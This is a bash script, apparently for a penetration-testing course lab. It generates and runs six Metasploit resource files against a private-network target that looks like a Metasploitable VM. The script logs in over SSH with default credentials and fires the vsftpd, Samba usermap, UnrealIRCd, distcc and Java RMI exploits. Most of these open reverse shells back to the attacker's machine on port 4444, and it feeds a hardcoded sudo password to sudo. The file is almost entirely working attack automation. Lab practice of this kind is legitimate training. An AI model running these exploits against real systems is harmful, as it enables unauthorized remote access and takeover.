#!/bin/bash
# Kali: the six Part 2 modules, one Metasploit console per module so that a crash in one cannot take the rest.
set -u
T=192.168.175.135
L=192.168.175.131
D=/tmp/p2
mkdir -p $D; rm -f $D/*.log $D/*.rc

mkrc() { cat > "$D/$1.rc"; }

mkrc ssh_login <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
use auxiliary/scanner/ssh/ssh_login
set USERNAME msfadmin
set PASSWORD msfadmin
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 5
sessions -l
exit -y
RC

mkrc vsftpd <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/unix/ftp/vsftpd_234_backdoor
set PAYLOAD cmd/unix/interact
set RPORT 21
run
sleep 5
sessions -l
exit -y
RC

mkrc samba <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/samba/usermap_script
set PAYLOAD cmd/unix/reverse
set RPORT 445
run
sleep 5
sessions -l
exit -y
RC

mkrc unreal <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/unix/irc/unreal_ircd_3281_backdoor
set PAYLOAD cmd/unix/reverse
set RPORT 6667
run
sleep 5
sessions -l
exit -y
RC

mkrc distcc <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/unix/misc/distcc_exec
set PAYLOAD cmd/unix/reverse
set RPORT 3632
run
sleep 5
sessions -l
exit -y
RC

mkrc java_rmi <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/misc/java_rmi_server
set PAYLOAD java/meterpreter/reverse_tcp
set RPORT 1099
run
sleep 5
sessions -l
exit -y
RC

for m in ssh_login vsftpd samba unreal distcc java_rmi; do
  echo "=== 2.$m ==="
  echo kali | sudo -S timeout -k 15 120 msfconsole -q -n -r "$D/$m.rc" </dev/null > "$D/$m.log" 2>&1
  echo "msf_rc=$? ($m)"
  grep -E "session [0-9]+ opened|Exploit completed|Exploit failed|no session|Auxiliary module" "$D/$m.log" | tail -3
  grep -E "^(uid=|msfadmin|root|metasploitable)" "$D/$m.log" | head -2
  echo
done

echo "=== all sessions across the six consoles ==="
grep -hE "session [0-9]+ opened" $D/*.log
echo "=== END PART 2 ==="
